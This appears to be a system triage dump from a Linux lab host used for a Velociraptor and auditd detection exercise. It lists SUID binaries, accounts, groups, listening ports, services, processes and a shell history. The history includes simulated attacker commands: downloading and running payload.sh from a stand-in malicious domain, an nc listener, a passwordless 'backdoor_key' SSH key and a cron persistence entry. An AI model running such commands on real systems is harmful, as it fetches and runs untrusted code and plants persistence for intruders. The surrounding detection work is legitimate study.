/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/newgrp
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/chsh
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/passwd
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/umount
/home/champuser/.local/share/containers/storage/overlay/073ec47a8c22dcaa4d6e5758799ccefe2f9bde943685830b1bf6fd2395f5eabc/diff/usr/bin/su
/snap/core22/2133/usr/bin/chfn
/snap/core22/2133/usr/bin/chsh
/snap/core22/2133/usr/bin/gpasswd
/snap/core22/2133/usr/bin/mount
/snap/core22/2133/usr/bin/newgrp
/snap/core22/2133/usr/bin/passwd
/snap/core22/2133/usr/bin/su
/snap/core22/2133/usr/bin/sudo
/snap/core22/2133/usr/bin/umount
/snap/core22/2133/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core22/2133/usr/lib/openssh/ssh-keysign
/snap/core22/2133/usr/libexec/polkit-agent-helper-1
/snap/core22/2139/usr/bin/chfn
/snap/core22/2139/usr/bin/chsh
/snap/core22/2139/usr/bin/gpasswd
/snap/core22/2139/usr/bin/mount
/snap/core22/2139/usr/bin/newgrp
/snap/core22/2139/usr/bin/passwd
/snap/core22/2139/usr/bin/su
/snap/core22/2139/usr/bin/sudo
/snap/core22/2139/usr/bin/umount
/snap/core22/2139/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core22/2139/usr/lib/openssh/ssh-keysign
/snap/core22/2139/usr/libexec/polkit-agent-helper-1
/usr/bin/fusermount3
/usr/bin/gpasswd
/usr/bin/pkexec
/usr/bin/chfn
/usr/bin/mount
/usr/bin/newuidmap
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/passwd
/usr/bin/newgidmap
/usr/bin/umount
/usr/bin/sudo
/usr/bin/su
/usr/libexec/polkit-agent-helper-1
/usr/sbin/pppd
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/snapd/snap-confine
/usr/lib/xorg/Xorg.wrap
--------------------------------- Malicious Commands
chmod +x /usr/local/bin/velociraptor
velociraptor config generate -i
nano /root/server.config.yaml
nano /lib/systemd/system/velociraptor.service
systemctl daemon-reload
systemctl enable --now velociraptor
systemctl status velociraptor
systemctl restart velociraptor.service 
nano /root/server.config.yaml
systemctl restart velociraptor.service 
cls
clear
the key should be located in HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated however. The "Installer" section is non existent meaning the key doesnt exist
for whatever reason I was only able to locate 17 registry keys using the hunt function. Lets move to windows now
ls
pwd
cat server.config.yaml 
wget http://malicious-domain.com/payload.sh
chmod +x payload.sh
./payload.sh
nc -lvp 4444
ssh-keygen -t rsa -b 4096 -f /root/.ssh/backdoor_key -N ""
echo "* * * * * /tmp/persistence.sh" | crontab -
cd .ssh
cd /.ssh
wget http://malicious-domain.com/payload.sh
chmod +x payload.sh
./payload.sh
nc -lvp 4444
ssh-keygen -t rsa -b 4096 -f /root/.ssh/backdoor_key -N ""
echo "* * * * * /tmp/persistence.sh" | crontab -
apt install net-tools
cls
cleart
clear
install auditd
apt install auditd
clear
wget https://raw.githubusercontent.com/Neo23x0/auditd/refs/heads/master/auditrules -O /etc/audit/rules.d/audit.rules
clear
wget https://raw.githubusercontent.com/Neo23x0/auditd/refs/heads/master/audit.rules -O /etc/audit/rules.d/audit.rules
clear
systemctl restart audit.d
cleart
clear
systemctl restart auditd
systemctl status auditd
clear
tail /var/log/audit/auditlog
clear
tail /var/log/audit/audit.log
clear
wget https://research.cyfidant.com
clear
cat /var/log/audit/audit.log | grep wget
clear
grep wget /var/log/audit/audit.loc
grep wget /var/log/audit/audit.log
grep https://research.cyfidant.com /var/log/audit/audit.log
</pre>
</td>
<td>
<pre>
<pre>
List User Accounts
_apt
avahi
avahi-autoipd
backup
bin
champuser
colord
cups-pk-helper
daemon
dnsmasq
fwupd-refresh
games
gdm
geoclue
gnats
gnome-initial-setup
hplip
irc
kernoops
list
lp
mail
man
messagebus
news
nm-openvpn
nobody
proxy
pulse
root
rtkit
saned
speech-dispatcher
sssd
sudoadmin
sync
sys
syslog
systemd-network
systemd-oom
systemd-resolve
systemd-timesync
tcpdump
tss
usbmux
uucp
uuidd
whoopsie
www-data
-------------------------------- Networks opening
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 10.0.17.48:8001         0.0.0.0:*               LISTEN      721/velociraptor    
tcp        0      0 10.0.17.48:8003         0.0.0.0:*               LISTEN      721/velociraptor    
tcp        0      0 10.0.17.48:8889         0.0.0.0:*               LISTEN      721/velociraptor    
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      381/systemd-resolve 
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      645/cupsd           
tcp6       0      0 ::1:631                 :::*                    LISTEN      645/cupsd           
tcp6       0      0 :::8000                 :::*                    LISTEN      721/velociraptor    
udp        0      0 127.0.0.53:53           0.0.0.0:*                           381/systemd-resolve 
udp        0      0 0.0.0.0:5353            0.0.0.0:*                           491/avahi-daemon: r 
udp        0      0 0.0.0.0:51761           0.0.0.0:*                           491/avahi-daemon: r 
udp6       0      0 :::44447                :::*                                491/avahi-daemon: r 
udp6       0      0 :::5353                 :::*                                491/avahi-daemon: r 
raw6       0      0 :::58                   :::*                    7           496/NetworkManager  
--------------------------------- Local Groups Information
root:x:0:
daemon:x:1:
bin:x:2:
sys:x:3:
adm:x:4:syslog,champuser
tty:x:5:
disk:x:6:
lp:x:7:
mail:x:8:
news:x:9:
uucp:x:10:
man:x:12:
proxy:x:13:
kmem:x:15:
dialout:x:20:
fax:x:21:
voice:x:22:
cdrom:x:24:champuser
floppy:x:25:
tape:x:26:
sudo:x:27:champuser,sudoadmin
audio:x:29:pulse
dip:x:30:champuser
www-data:x:33:
backup:x:34:
operator:x:37:
list:x:38:
irc:x:39:
src:x:40:
gnats:x:41:
shadow:x:42:
utmp:x:43:
video:x:44:
sasl:x:45:
plugdev:x:46:champuser
staff:x:50:
games:x:60:
users:x:100:
nogroup:x:65534:
systemd-journal:x:101:
systemd-network:x:102:
systemd-resolve:x:103:
crontab:x:104:
messagebus:x:105:
systemd-timesync:x:106:
input:x:107:
sgx:x:108:
kvm:x:109:
render:x:110:
syslog:x:111:
_ssh:x:112:
tss:x:113:
bluetooth:x:114:
ssl-cert:x:115:
uuidd:x:116:
systemd-oom:x:117:
tcpdump:x:118:
avahi-autoipd:x:119:
netdev:x:120:
avahi:x:121:
lpadmin:x:122:champuser
rtkit:x:123:
whoopsie:x:124:
sssd:x:125:
fwupd-refresh:x:126:
nm-openvpn:x:127:
scanner:x:128:saned
saned:x:129:
colord:x:130:
geoclue:x:131:
pulse:x:132:
pulse-access:x:133:
gdm:x:134:
lxd:x:135:champuser
champuser:x:1000:
sambashare:x:136:champuser
sudoadmin:x:1001:
--------------------------------- services
  UNIT                                                  LOAD   ACTIVE SUB     DESCRIPTION
  accounts-daemon.service                               loaded active running Accounts Service
  acpid.service                                         loaded active running ACPI event daemon
  apparmor.service                                      loaded active exited  Load AppArmor profiles
  apport.service                                        loaded active exited  LSB: automatic crash report generation
  auditd.service                                        loaded active running Security Auditing Service
  avahi-daemon.service                                  loaded active running Avahi mDNS/DNS-SD Stack
  colord.service                                        loaded active running Manage, Install and Generate Color Profiles
  console-setup.service                                 loaded active exited  Set console font and keymap
  cron.service                                          loaded active running Regular background program processing daemon
  cups-browsed.service                                  loaded active running Make remote CUPS printers available locally
  cups.service                                          loaded active running CUPS Scheduler
  dbus.service                                          loaded active running D-Bus System Message Bus
  gdm.service                                           loaded active running GNOME Display Manager
  irqbalance.service                                    loaded active running irqbalance daemon
  kerneloops.service                                    loaded active running Tool to automatically collect and submit kernel crash signatures
  keyboard-setup.service                                loaded active exited  Set the console keyboard layout
  kmod-static-nodes.service                             loaded active exited  Create List of Static Device Nodes
  ModemManager.service                                  loaded active running Modem Manager
  networkd-dispatcher.service                           loaded active running Dispatcher daemon for systemd-networkd
  NetworkManager-wait-online.service                    loaded active exited  Network Manager Wait Online
  NetworkManager.service                                loaded active running Network Manager
  openvpn.service                                       loaded active exited  OpenVPN service
  packagekit.service                                    loaded active running PackageKit Daemon
  plymouth-quit-wait.service                            loaded active exited  Hold until boot process finishes up
  plymouth-read-write.service                           loaded active exited  Tell Plymouth To Write Out Runtime Data
  plymouth-start.service                                loaded active exited  Show Plymouth Boot Screen
  podman-restart.service                                loaded active exited  Podman Start All Containers With Restart Policy Set To Always
  polkit.service                                        loaded active running Authorization Manager
  power-profiles-daemon.service                         loaded active running Power Profiles daemon
  rsyslog.service                                       loaded active running System Logging Service
  rtkit-daemon.service                                  loaded active running RealtimeKit Scheduling Policy Service
  setvtrgb.service                                      loaded active exited  Set console scheme
  snapd.apparmor.service                                loaded active exited  Load AppArmor profiles managed internally by snapd
  snapd.seeded.service                                  loaded active exited  Wait until snapd is fully seeded
  snapd.service                                         loaded active running Snap Daemon
  switcheroo-control.service                            loaded active running Switcheroo Control Proxy service
  systemd-binfmt.service                                loaded active exited  Set Up Additional Binary Formats
  systemd-fsck@dev-disk-by\x2duuid-4015\x2d7165.service loaded active exited  File System Check on /dev/disk/by-uuid/4015-7165
  systemd-journal-flush.service                         loaded active exited  Flush Journal to Persistent Storage
  systemd-journald.service                              loaded active running Journal Service
  systemd-logind.service                                loaded active running User Login Management
  systemd-modules-load.service                          loaded active exited  Load Kernel Modules
  systemd-oomd.service                                  loaded active running Userspace Out-Of-Memory (OOM) Killer
  systemd-random-seed.service                           loaded active exited  Load/Save Random Seed
  systemd-remount-fs.service                            loaded active exited  Remount Root and Kernel File Systems
  systemd-resolved.service                              loaded active running Network Name Resolution
  systemd-sysctl.service                                loaded active exited  Apply Kernel Variables
  systemd-sysusers.service                              loaded active exited  Create System Users
  systemd-timesyncd.service                             loaded active running Network Time Synchronization
  systemd-tmpfiles-setup-dev.service                    loaded active exited  Create Static Device Nodes in /dev
  systemd-tmpfiles-setup.service                        loaded active exited  Create Volatile Files and Directories
  systemd-udev-trigger.service                          loaded active exited  Coldplug All udev Devices
  systemd-udevd.service                                 loaded active running Rule-based Manager for Device Events and Files
  systemd-update-utmp.service                           loaded active exited  Record System Boot/Shutdown in UTMP
  systemd-user-sessions.service                         loaded active exited  Permit User Sessions
  udisks2.service                                       loaded active running Disk Manager
  ufw.service                                           loaded active exited  Uncomplicated firewall
  unattended-upgrades.service                           loaded active running Unattended Upgrades Shutdown
  upower.service                                        loaded active running Daemon for power management
  user-runtime-dir@1000.service                         loaded active exited  User Runtime Directory /run/user/1000
  user@1000.service                                     loaded active running User Manager for UID 1000
  velociraptor.service                                  loaded active running Velociraprot linux amd64
  wpa_supplicant.service                                loaded active running WPA supplicant

LOAD   = Reflects whether the unit definition was properly loaded.
ACTIVE = The high-level unit activation state, i.e. generalization of SUB.
SUB    = The low-level unit activation state, values depend on unit type.
63 loaded units listed. Pass --all to see loaded but inactive units, too.
To show all installed unit files use 'systemctl list-unit-files'.
--------------------------------- List Processes
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.2 168036 12752 ?        Ss   11:08   0:08 /sbin/init splash
root           2  0.0  0.0      0     0 ?        S    11:08   0:00 [kthreadd]
root           3  0.0  0.0      0     0 ?        S    11:08   0:00 [pool_workqueue_release]
root           4  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-rcu_g]
root           5  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-rcu_p]
root           6  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-slub_]
root           7  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-netns]
root          10  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/0:0H-events_highpri]
root          12  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-mm_pe]
root          13  0.0  0.0      0     0 ?        I    11:08   0:00 [rcu_tasks_kthread]
root          14  0.0  0.0      0     0 ?        I    11:08   0:00 [rcu_tasks_rude_kthread]
root          15  0.0  0.0      0     0 ?        I    11:08   0:00 [rcu_tasks_trace_kthread]
root          16  0.0  0.0      0     0 ?        S    11:08   0:00 [ksoftirqd/0]
root          17  0.0  0.0      0     0 ?        I    11:08   0:04 [rcu_preempt]
root          18  0.0  0.0      0     0 ?        S    11:08   0:00 [migration/0]
root          19  0.0  0.0      0     0 ?        S    11:08   0:00 [idle_inject/0]
root          20  0.0  0.0      0     0 ?        S    11:08   0:00 [cpuhp/0]
root          21  0.0  0.0      0     0 ?        S    11:08   0:00 [cpuhp/1]
root          22  0.0  0.0      0     0 ?        S    11:08   0:00 [idle_inject/1]
root          23  0.0  0.0      0     0 ?        S    11:08   0:00 [migration/1]
root          24  0.0  0.0      0     0 ?        S    11:08   0:00 [ksoftirqd/1]
root          26  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/1:0H-events_highpri]
root          29  0.0  0.0      0     0 ?        S    11:08   0:00 [kdevtmpfs]
root          30  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-inet_]
root          31  0.6  0.0      0     0 ?        S    11:08   3:21 [kauditd]
root          32  0.0  0.0      0     0 ?        S    11:08   0:00 [khungtaskd]
root          33  0.0  0.0      0     0 ?        S    11:08   0:00 [oom_reaper]
root          35  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-write]
root          36  0.0  0.0      0     0 ?        S    11:08   0:06 [kcompactd0]
root          38  0.0  0.0      0     0 ?        SN   11:08   0:00 [ksmd]
root          39  0.0  0.0      0     0 ?        SN   11:08   0:00 [khugepaged]
root          40  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kinte]
root          41  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kbloc]
root          42  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-blkcg]
root          43  0.0  0.0      0     0 ?        S    11:08   0:00 [irq/9-acpi]
root          44  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-tpm_d]
root          45  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-ata_s]
root          46  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-md]
root          47  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-md_bi]
root          48  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-edac-]
root          49  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-devfr]
root          50  0.0  0.0      0     0 ?        S    11:08   0:00 [watchdogd]
root          51  0.0  0.0      0     0 ?        I<   11:08   0:11 [kworker/0:1H-kblockd]
root          52  0.0  0.0      0     0 ?        S    11:08   0:06 [kswapd0]
root          53  0.0  0.0      0     0 ?        S    11:08   0:00 [ecryptfs-kthread]
root          55  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kthro]
root          56  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-acpi_]
root          57  0.0  0.0      0     0 ?        S    11:08   0:00 [scsi_eh_0]
root          58  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-scsi_]
root          59  0.0  0.0      0     0 ?        S    11:08   0:00 [scsi_eh_1]
root          60  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-scsi_]
root          61  0.0  0.0      0     0 ?        S    11:08   0:00 [scsi_eh_2]
root          62  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-scsi_]
root          66  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-mld]
root          67  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-ipv6_]
root          76  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kstrp]
root          78  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/u7:0]
root          79  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/u8:0]
root          80  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/u9:0]
root          94  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-charg]
root         113  0.0  0.0      0     0 ?        I<   11:08   0:11 [kworker/1:1H-kblockd]
root         146  0.0  0.0      0     0 ?        I    11:08   0:12 [kworker/u4:1-ext4-rsv-conversion]
root         181  0.1  0.0      0     0 ?        S    11:08   0:38 [jbd2/sda3-8]
root         182  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-ext4-]
root         221  0.1  3.3 469244 203208 ?       S<s  11:09   0:50 /lib/systemd/systemd-journald
root         253  0.0  0.1  26888  6608 ?        Ss   11:09   0:00 /lib/systemd/systemd-udevd
root         306  0.0  0.0      0     0 ?        I<   11:09   0:00 [kworker/R-ttm]
root         308  0.0  0.0      0     0 ?        I<   11:09   0:00 [kworker/R-crypt]
systemd+     378  0.1  0.1  14836  6272 ?        Ss   11:09   0:49 /lib/systemd/systemd-oomd
systemd+     381  0.0  0.1  26464 10096 ?        Ss   11:09   0:01 /lib/systemd/systemd-resolved
systemd+     385  0.0  0.1  89388  6144 ?        Ssl  11:09   0:00 /lib/systemd/systemd-timesyncd
root         391  2.3  0.0  11872  2692 ?        S<sl 11:09  12:34 /sbin/auditd
root         424  0.0  0.0      0     0 ?        S    11:09   0:00 [audit_prune_tree]
root         487  0.0  0.1 240040  6968 ?        Ssl  11:09   0:01 /usr/libexec/accounts-daemon
root         488  0.0  0.0   2816  1920 ?        Ss   11:09   0:00 /usr/sbin/acpid
avahi        491  0.0  0.0   7632  3712 ?        Ss   11:09   0:01 avahi-daemon: running [ubuntu-28.local]
root         493  0.0  0.0   9496  2688 ?        Ss   11:09   0:00 /usr/sbin/cron -f -P
message+     494  0.0  0.1  11120  6656 ?        Ss   11:09   0:02 @dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
root         496  0.0  0.2 261108 14912 ?        Ssl  11:09   0:04 /usr/sbin/NetworkManager --no-daemon
root         502  0.0  0.0  82768  3328 ?        Ssl  11:09   0:01 /usr/sbin/irqbalance --foreground
root         506  0.0  0.2  41200 13824 ?        Ss   11:09   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
root         508  0.0  0.1 243096 10256 ?        Ssl  11:09   0:02 /usr/libexec/polkitd --no-debug
root         509  0.0  0.0 240068  5888 ?        Ssl  11:09   0:00 /usr/libexec/power-profiles-daemon
syslog       511  0.0  0.0 222404  4480 ?        Ssl  11:09   0:00 /usr/sbin/rsyslogd -n -iNONE
root         515  0.0  0.3 1849620 23012 ?       Ssl  11:09   0:06 /usr/lib/snapd/snapd
root         517  0.0  0.0 236380  5760 ?        Ssl  11:09   0:00 /usr/libexec/switcheroo-control
root         522  0.0  0.1  15400  6648 ?        Ss   11:09   0:00 /lib/systemd/systemd-logind
root         525  0.0  0.1 393080 10072 ?        Ssl  11:09   0:00 /usr/libexec/udisks2/udisksd
root         528  0.0  0.0  16504  4352 ?        Ss   11:09   0:00 /sbin/wpa_supplicant -u -s -O /run/wpa_supplicant
avahi        551  0.0  0.0   7444  1408 ?        S    11:09   0:00 avahi-daemon: chroot helper
root         580  0.0  0.1 317972  7736 ?        Ssl  11:09   0:00 /usr/sbin/ModemManager
root         593  0.0  0.4 6166548 27960 ?       Ssl  11:09   0:13 /usr/local/bin/velociraptor --config /root/server.config.yaml frontend -v
root         614  0.0  0.2 118192 15872 ?        Ssl  11:09   0:00 /usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal
root         641  0.0  0.1 241344  7808 ?        Ssl  11:09   0:00 /usr/sbin/gdm3
root         645  0.0  0.1  73028 10752 ?        Ss   11:09   0:00 /usr/sbin/cupsd -l
root         691  0.0  0.1 172068  9856 ?        Ssl  11:09   0:00 /usr/sbin/cups-browsed
kernoops     707  0.0  0.0  13092  2456 ?        Ss   11:09   0:00 /usr/sbin/kerneloops --test
kernoops     712  0.0  0.0  13092  2324 ?        Ss   11:09   0:00 /usr/sbin/kerneloops
root         721  0.2  0.8 6168788 53052 ?       Sl   11:09   1:25 /usr/local/bin/velociraptor --config /root/server.config.yaml frontend -v
rtkit        745  0.0  0.0 154004  3328 ?        SNsl 11:09   0:00 /usr/libexec/rtkit-daemon
root         968  0.0  0.1 242228  7296 ?        Ssl  11:09   0:00 /usr/libexec/upowerd
root         974  0.0  0.2 298380 15420 ?        Ssl  11:09   0:00 /usr/libexec/packagekitd
colord      1109  0.0  0.1 245376 10104 ?        Ssl  11:09   0:00 /usr/libexec/colord
root        1169  0.0  0.1 391920 10548 ?        Sl   11:09   0:00 gdm-session-worker [pam/gdm-password]
champus+    1173  0.0  0.1  17984 10240 ?        Ss   11:09   0:02 /lib/systemd/systemd --user
champus+    1174  0.0  0.0 169964  4316 ?        S    11:09   0:00 (sd-pam)
champus+    1180  0.0  0.0  39568  4480 ?        S<sl 11:09   0:00 /usr/bin/pipewire
champus+    1181  0.0  0.0  23456  4480 ?        Ssl  11:09   0:00 /usr/bin/pipewire-media-session
champus+    1182  0.0  0.2 2132512 16868 ?       S<sl 11:09   0:00 /usr/bin/pulseaudio --daemonize=no --log-target=journal
champus+    1193  0.0  0.1 240892  6428 ?        Sl   11:09   0:00 /usr/bin/gnome-keyring-daemon --daemonize --login
champus+    1201  0.0  0.0 162432  5504 tty2     Ssl+ 11:09   0:00 /usr/libexec/gdm-x-session --run-script env GNOME_SHELL_SESSION_MODE=ubuntu /usr/bin/gnome-session --session=ubuntu
champus+    1203  0.2  1.5 656076 94788 tty2     Sl+  11:09   1:22 /usr/lib/xorg/Xorg vt2 -displayfd 3 -auth /run/user/1000/gdm/Xauthority -nolisten tcp -background none -noreset -keeptty -novtswitch -verbose 3
champus+    1214  0.0  0.1  10320  6528 ?        Ss   11:09   0:02 /usr/bin/dbus-daemon --session --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
champus+    1215  0.0  0.1 612836  6784 ?        Ssl  11:09   0:00 /usr/libexec/xdg-document-portal
champus+    1218  0.0  0.0 236156  5504 ?        Ssl  11:09   0:00 /usr/libexec/xdg-permission-store
root        1224  0.0  0.0   2796  1792 ?        Ss   11:09   0:00 fusermount3 -o rw,nosuid,nodev,fsname=portal,auto_unmount,subtype=portal -- /run/user/1000/doc
champus+    1252  0.0  0.2 223044 12544 tty2     Sl+  11:09   0:00 /usr/libexec/gnome-session-binary --session=ubuntu
champus+    1341  0.0  0.1 309728  7296 ?        Ssl  11:09   0:00 /usr/libexec/at-spi-bus-launcher
champus+    1347  0.0  0.0   8564  4352 ?        S    11:09   0:00 /usr/bin/dbus-daemon --config-file=/usr/share/defaults/at-spi2/accessibility.conf --nofork --print-address 11 --address=unix:path=/run/user/1000/at-spi/bus_1
champus+    1390  0.0  0.0  91912  4736 ?        Ssl  11:09   0:00 /usr/libexec/gnome-session-ctl --monitor
champus+    1406  0.0  0.1 240648  6656 ?        Ssl  11:09   0:00 /usr/libexec/gvfsd
champus+    1418  0.0  0.0 380896  5888 ?        Sl   11:09   0:00 /usr/libexec/gvfsd-fuse /run/user/1000/gvfs -f
champus+    1423  0.0  0.2 519128 12672 ?        Ssl  11:09   0:00 /usr/libexec/gnome-session-binary --systemd-service --session=ubuntu
champus+    1468  1.4  4.7 4242500 286388 ?      Ssl  11:09   7:35 /usr/bin/gnome-shell
champus+    1516  0.0  0.2 583040 17024 ?        Sl   11:09   0:00 /usr/libexec/gnome-shell-calendar-server
champus+    1522  0.0  0.3 1072140 21504 ?       Ssl  11:09   0:00 /usr/libexec/evolution-source-registry
champus+    1530  0.0  0.4 597216 27264 ?        Sl   11:09   0:00 /usr/libexec/goa-daemon
champus+    1533  0.0  0.4 840468 24960 ?        Ssl  11:09   0:00 /usr/libexec/evolution-calendar-factory
champus+    1542  0.0  0.1 338404 11136 ?        Sl   11:09   0:00 /usr/libexec/goa-identity-service
champus+    1543  0.0  0.1 315892  9216 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-udisks2-volume-monitor
champus+    1553  0.0  0.1 315212  6784 ?        Ssl  11:09   0:02 /usr/libexec/gvfs-afc-volume-monitor
champus+    1561  0.0  0.0 236460  5760 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-mtp-volume-monitor
champus+    1563  0.0  0.0 156940  5376 ?        Ssl  11:09   0:00 /usr/libexec/dconf-service
champus+    1572  0.0  0.3 672364 23680 ?        Ssl  11:09   0:00 /usr/libexec/evolution-addressbook-factory
champus+    1573  0.0  0.0 236636  6016 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-goa-volume-monitor
champus+    1577  0.0  0.1 237416  6144 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-gphoto2-volume-monitor
champus+    1594  0.0  0.1 314868  7680 ?        Sl   11:09   0:00 /usr/libexec/gvfsd-trash --spawner :1.19 /org/gtk/gvfs/exec_spaw/0
champus+    1603  0.0  0.3 2599500 21508 ?       Sl   11:09   0:00 /usr/bin/gjs /usr/share/gnome-shell/org.gnome.Shell.Notifications
champus+    1606  0.0  0.1 162756  7040 ?        Sl   11:09   0:00 /usr/libexec/at-spi2-registryd --use-gnome-session
champus+    1618  0.0  0.0   2892  1664 ?        Ss   11:09   0:00 sh -c /usr/bin/ibus-daemon --panel disable $([ "$XDG_SESSION_TYPE" = "x11" ] && echo "--xim")
champus+    1619  0.0  0.0 310392  5760 ?        Ssl  11:09   0:00 /usr/libexec/gsd-a11y-settings
champus+    1622  0.0  0.1 315500  8484 ?        Sl   11:09   0:19 /usr/bin/ibus-daemon --panel disable --xim
champus+    1624  0.0  0.3 537204 19428 ?        Ssl  11:09   0:00 /usr/libexec/gsd-color
champus+    1630  0.0  0.1 375436 11520 ?        Ssl  11:09   0:00 /usr/libexec/gsd-datetime
champus+    1633  0.0  0.1 312080  7040 ?        Ssl  11:09   0:01 /usr/libexec/gsd-housekeeping
champus+    1634  0.0  0.2 341424 16108 ?        Ssl  11:09   0:00 /usr/libexec/gsd-keyboard
champus+    1638  0.0  0.3 717624 19908 ?        Ssl  11:09   0:00 /usr/libexec/gsd-media-keys
champus+    1640  0.0  0.3 525040 19320 ?        Ssl  11:09   0:00 /usr/libexec/gsd-power
champus+    1642  0.0  0.1 249872  9344 ?        Ssl  11:09   0:00 /usr/libexec/gsd-print-notifications
champus+    1643  0.0  0.1 232272  6784 ?        Sl   11:09   0:00 /usr/libexec/gsd-disk-utility-notify
champus+    1644  0.0  0.0 457856  5888 ?        Ssl  11:09   0:00 /usr/libexec/gsd-rfkill
champus+    1646  0.0  0.0 236292  5504 ?        Ssl  11:09   0:00 /usr/libexec/gsd-screensaver-proxy
champus+    1649  0.0  0.1 465780  8192 ?        Ssl  11:09   0:00 /usr/libexec/gsd-sharing
champus+    1654  0.0  0.1 312272  6656 ?        Ssl  11:09   0:00 /usr/libexec/gsd-smartcard
champus+    1657  0.0  0.8 762828 52624 ?        Sl   11:09   0:00 /usr/libexec/evolution-data-server/evolution-alarm-notify
champus+    1661  0.0  0.1 319312  7808 ?        Ssl  11:09   0:00 /usr/libexec/gsd-sound
champus+    1665  0.0  0.2 268020 15892 ?        Ssl  11:09   0:00 /usr/libexec/gsd-wacom
champus+    1674  0.0  0.2 343292 18172 ?        Ssl  11:09   0:00 /usr/libexec/gsd-xsettings
champus+    1693  0.0  0.1 237312  6272 ?        Sl   11:09   0:00 /usr/libexec/ibus-dconf
champus+    1695  0.0  0.3 272488 21236 ?        Sl   11:09   0:04 /usr/libexec/ibus-extension-gtk3
champus+    1701  0.0  0.3 194160 20792 ?        Sl   11:09   0:00 /usr/libexec/ibus-x11 --kill-daemon
champus+    1706  0.0  0.1 237264  6400 ?        Sl   11:09   0:00 /usr/libexec/ibus-portal
champus+    1723  0.0  0.2 342364 13184 ?        Sl   11:09   0:00 /usr/libexec/gsd-printer
champus+    1733  0.0  0.0  39136  4224 ?        Ss   11:09   0:00 /snap/snapd-desktop-integration/315/usr/bin/snapd-desktop-integration
champus+    1745  0.0  0.1 623772 10496 ?        Ssl  11:09   0:01 /usr/libexec/xdg-desktop-portal
champus+    1765  0.0  0.8 1395884 54488 ?       Ssl  11:09   0:02 /usr/libexec/xdg-desktop-portal-gnome
champus+    1851  0.0  0.4 2534008 25116 ?       Sl   11:09   0:00 /usr/bin/gjs /usr/share/gnome-shell/org.gnome.ScreenSaver
champus+    1855  0.0  1.1 915040 68504 ?        Sl   11:09   0:00 /snap/snapd-desktop-integration/315/usr/bin/snapd-desktop-integration
champus+    1874  0.0  0.1 163612  6784 ?        Sl   11:09   0:06 /usr/libexec/ibus-engine-simple
champus+    1875  0.0  0.4 719576 30220 ?        SNsl 11:09   0:02 /usr/libexec/tracker-miner-fs-3
champus+    1926  0.0  0.2 342028 17920 ?        Ssl  11:09   0:00 /usr/libexec/xdg-desktop-portal-gtk
champus+    1962  0.0  0.0 163048  5760 ?        Ssl  11:09   0:00 /usr/libexec/gvfsd-metadata
champus+    1997  0.0  0.5 537936 33792 ?        Sl   11:10   0:02 update-notifier
champus+    3887  0.0  0.0  41316  2688 ?        S    11:16   0:00 podman
champus+    9538  0.0  1.0 1203740 62444 ?       Sl   11:40   0:05 /usr/bin/nautilus --gapplication-service
champus+    9568  3.6 11.7 12402388 715020 ?     Sl   11:42  18:06 /snap/firefox/7177/usr/lib/firefox/firefox
